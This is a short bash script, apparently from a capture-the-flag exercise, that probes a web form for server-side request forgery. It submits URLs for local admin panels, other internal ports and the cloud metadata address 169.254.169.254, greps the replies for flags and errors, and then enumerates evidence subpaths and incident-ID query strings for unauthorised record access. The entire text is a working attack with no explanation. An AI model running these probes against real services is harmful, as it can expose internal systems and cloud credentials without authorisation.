#!/bin/bash
B=http://89.108.127.99:15248
for U in 'http://127.0.0.1:15248/admin' 'http://127.0.0.1:5000/' 'http://127.0.0.1:8080/' 'http://169.254.169.254/latest/meta-data/'; do
  sleep 0.4
  echo "== evidence_url=$U =="
  curl -s -m 20 -X POST "$B/submit" --data-urlencode 'bank=TestBank' --data-urlencode 'subject=ssrf-probe' --data-urlencode 'note=probe' --data-urlencode "evidence_url=$U" -o /tmp/ast/s.html -w '%{http_code} %{size_download}\n'
  grep -aoiE '.{0,60}(flag|CTF365|admin|panel|ошибк|error|карточк|недоступ|timeout|refused).{0,100}' /tmp/ast/s.html | head -6
done
echo '== подпути RF =='
for P in preview card meta fetch; do
  sleep 0.25
  printf 'RF/%s -> %s\n' "$P" "$(curl -s -m 8 -o /tmp/ast/r -w '%{http_code}' "$B/evidence/RF-c95c3bcad7ae1761/$P")"
done
echo '== публичный просмотр наблюдения query =='
for Q in '/submit?inc=INC-5045a88a7d42d60d' '/?inc=INC-5045a88a7d42d60d' '/submit?id=INC-5045a88a7d42d60d'; do
  sleep 0.25
  printf '%s -> %s %s\n' "$Q" "$(curl -s -m 8 -o /tmp/ast/q -w '%{http_code}' "$B$Q")" "$(grep -ac '5045a88a' /tmp/ast/q)"
done
echo DONE
